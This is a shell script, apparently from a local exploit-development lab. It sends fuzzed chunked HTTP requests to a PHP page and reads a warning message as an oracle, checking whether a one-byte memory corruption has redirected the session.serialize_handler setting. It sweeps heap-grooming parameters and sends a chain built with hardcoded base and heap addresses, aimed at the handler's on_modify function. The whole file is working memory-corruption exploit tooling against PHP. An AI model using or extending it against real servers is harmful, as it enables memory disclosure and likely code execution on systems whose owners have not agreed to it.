#!/bin/sh
# Read back the worker's session.serialize_handler text per request shape.
#
# leak.php calls session_start(), and PHP names the serialization handler in a warning when the
# handler is unknown. That warning prints the per-directory ini entry's value text verbatim, so
# the handler name in the response IS the corrupted word: when our one-byte corruption redirects
# the entry's zend_string, the printed handler changes even though the static counter page stays
# identical. This is the byte-level oracle the counter page cannot give.
#
# usage: sh tmp/lab/handlerwatch.sh [tags...]
set -u
cd . || exit 1
LAB=tmp/lab
DOC=$LAB/htdocs
PORT="${PORT:-8640}"
OUT=$LAB/handlerwatch.out
: > "$OUT"

probe() {
    # $1 = label, remaining = labfuzz args
    label="$1"; shift
    dir=$LAB/hw/$label
    rm -rf "$dir"; mkdir -p "$dir"
    PORT=$PORT DOC=$DOC N=1 TAG="hw_$label" ARGS="-timeout 40s -repeat 1 -path /leak.php -dump $dir $*" \
        sh $LAB/fast.sh >/dev/null 2>&1
    body=$(ls "$dir"/*.html 2>/dev/null | head -1)
    if [ -z "$body" ]; then
        echo "NORESP $label" | tee -a "$OUT"
        return
    fi
    handler=$(sed -n 's/.*serialization handler "\([^"]*\)".*/\1/p' "$body" | head -1)
    size=$(wc -c < "$body" | tr -d ' ')
    cores=$(ls $LAB/cores-hw_$label 2>/dev/null | wc -l | tr -d ' ')
    echo "SHAPE $label size=$size cores=$cores handler=[$handler]" | tee -a "$OUT"
}

SPEC="${SPEC:-$LAB/plain-spec.json}"
python3 $LAB/mkht2.py "$SPEC" >/dev/null 2>&1

for g in 0 4 8 16 26; do
    for cl in 16 24 28 31; do
        probe "g${g}_cl${cl}" -chunked -mode mix -cmode progress -size 1048576 \
            -ckgroom "$g" -cklen "$cl" -ckurl
    done
done

# The chain shape from chainbuild, which is the one aimed at the on_modify handler.
CK=$(bin/chainbuild -stage leak -base 0x7ffff3a00000 -heap 0x555555800000 -text-off 32 -fd 3 \
    -out-hex "$LAB/hw-chain.txt" >/dev/null 2>&1; cat "$LAB/hw-chain.txt" | tr -d '\n\r ')
probe "chain" -chunked -mode mix -cmode progress -size 1048576 -cklen 24 -ckgroom 26 -ckurl -ckseq "$CK"

echo "HANDLERWATCHDONE" | tee -a "$OUT"
